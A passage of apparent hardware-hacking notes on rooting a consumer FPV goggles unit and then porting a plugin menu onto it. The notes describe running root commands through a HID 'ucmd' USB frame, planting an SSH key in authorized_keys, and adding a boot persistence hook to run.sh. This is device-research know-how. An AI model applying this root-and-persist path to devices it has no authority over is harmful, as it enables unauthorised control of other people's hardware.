   (`HostKeyAlias=192.168.3.100`), key stays on the PC. Works over USB-RNDIS
   (`192.168.3.100`) or the goggles Wi-Fi AP (gateway `192.168.42.1`).
3. **Persistence over the SSH session (stdin, as root)** — pipes an
   `install_manager` script that appends a hook to `/local/shell/run.sh` (the
   JFFS2 userapp; pristine orig SHA `f22c997f7873905dbf105dddb5aaf5b2f2871e6a676af5889a07c2af942517f6`,
   inserted before the first standalone `exit`). No flash partition writes; the
   `run.sh` edit is hash-guarded and reversible (`rollback`).

**Net:** confirms our inferred chain, but the primitive is **HID `ucmd`**, not
`ar_dbg_service`, and it is purely a **key-drop + SSH** flow — no `/dev/mem`, no
memory-corruption, no signature bypass, no flashing. Our one bug was a 4-byte
frame offset. This is the clean, no-solder root path for stock X.

## Bottom line for rooting X (final, 2026-12-12)

The one real enabler: **`dropbear` SSH is already listening on `:22`**. Root
needs a key in `authorized_keys`. The clean way to drop it is now confirmed.

**The clean root path — HID `ucmd` (no flash, no solder), CONFIRMED by the
frame analysis above.** Our earlier HID attempt "never executed" only because the frame was
4 bytes off (tag at 0x2c / 304 B instead of 0x30 / 308 B). With the corrected
308-byte ARTO frame ([`tools/goggles-hid-ucmd.py`](../tools/goggles-hid-ucmd.py)):
drive USB `1d6b:0104` interface 02 → `ucmd` runs as root via `popen` → append an
SSH pubkey to `/root/.ssh/authorized_keys` → `ssh root@192.168.3.100`. No
`/dev/mem`, no memory-corruption, no signature bypass, no flashing. The vector
is now fully in-repo.

- **Next step (read-only confirmation):** `sudo python3 tools/goggles-hid-ucmd.py`
  (sends `ucmd id`). A root `id` reply on EP `0x83` proves RCE on *this* unit.
- **Then (gated device write):** send the key-enroll sequence (the script block
  above) to drop your pubkey, then SSH in. This path touches only
  files under `/root/.ssh`, not flash.

**What is exhausted / not needed:**

- The three network daemons (`ar_dbg_service` bb-only, `ar_fpv_upgrade` webui
  signature-checked, `fpv_grd_service` fixed/numeric) have no network RCE — but
  they are not needed: the HID `ucmd` primitive is the vector.
- **SSH password** is the uncracked `$1$ShTcuFXK$…` hash — irrelevant now (we add
  a key instead of guessing the password).

**Fallbacks (not needed for root, kept for reference):**

1. **Signed alpha `20.22.4` OTA flash** — deeper access (`root:artosyn` +
   plaintext U-Boot); needs UART; **never write SPL / raw V1 firmware to X**.

**Verdict:** stock-X root is solved — HID `ucmd` with the corrected frame.
The primitive is in-repo. Confirm read-only with `goggles-hid-ucmd.py`, then key-drop +
SSH.

## Userspace port: plugin layer + on-screen menu (2026-12-27) [CONFIRMED, live]

Ported and run on a rooted stock X (39.44.18); code and installer in
[`plugin-layer/goggles-x`](../plugin-layer/goggles-x/README.md).

- **Display stack:** `GlassesUI` is a **Qt 4.8.7 QWS server**
  (`/tmp/GlassesUI -qws -nomouse -t 3 -v 0`), libraries in `/lib`
  (`libQtGui.so.4.8.7`), socket `/tmp/qtembedded-0/QtEmbedded-0`,
  `QT_QWS_FONTDIR=/tmp/font`. Multi-process client mode is compiled in; a
  foreign client window (`WindowStaysOnTopHint`, translucent) stays above the
  stock menus without flicker. Stylesheets are compiled out
  (`QT_NO_STYLE_STYLESHEET`); rich-text HTML in a `QLabel` works.
  `/dev/fb0` is `arfb`, 1920×1080 visible, 32 bpp, virtual 1920×3240.
- **Toolchain pitfalls:** programs linked with `BIND_NOW` segfault inside the
  firmware's glibc 2.21 `ld.so` during relocation (`-z lazy` works). The Qt
  client teardown fails at exit (`QWSLock::down(): Invalid argument`, then
  `free(): invalid pointer`, process left spinning); `_exit()` avoids it.
- **Keys:** same datagrams and codes as V1 (UDP `127.0.0.1:6222`,
  `40 <key> <flag>`; UP 0, DOWN 1, MIDDLE 4, RECORD 6, BACK 7; flag 1 = long).
  `fpv_grd_service` imports `connect`, `send`, `sendto`, `socket`. On the
  loopback sniff each datagram appears twice (outgoing + incoming copy); under
  boot load the two can arrive >60 ms apart, so drop the `PACKET_OUTGOING` copy.
- **Long BACK** switches the video input on the X; **long UP** opens a hidden
  GlassesUI page "ADC Value / save" (`slotSaveAdcClicked`) whose save button
  writes the live IR proximity reading to `/factory/fact_calib.json`
  (`{"iradc_threshold": N}`, factory value on our unit 522). Previous versions
  of that file survive as JFFS2 nodes in `/dev/mtd5ro` (`factory`, 2 MiB) and
  can be read back and restored.
- **keyshim bug:** the ARM `getpeername` syscall number in the original shim was
  368 (`fanotify_mark`); correct is 287. `shimtest` on the X: 2 failures with
  368, 20/20 with 287.
- **Boot hook point:** `run.sh` (460 lines) starts `fpv_grd_service $BOARD_VER &`
  at line 402; the RTSP server is `miniRtspServer_fpv --enc avc_encoder-0
  --rpc_sink icc_proxy_rpc_sink-1` (TCP 554). `/local` (`mtdblock17`, jffs2,
  13 MB) has ~1.9 MB free. Busybox 1.25 `tar` has no `z`; use `gzip -dc | tar xf -`.
  `reboot` is `/sbin/reboot`, not on dropbear's `PATH`.
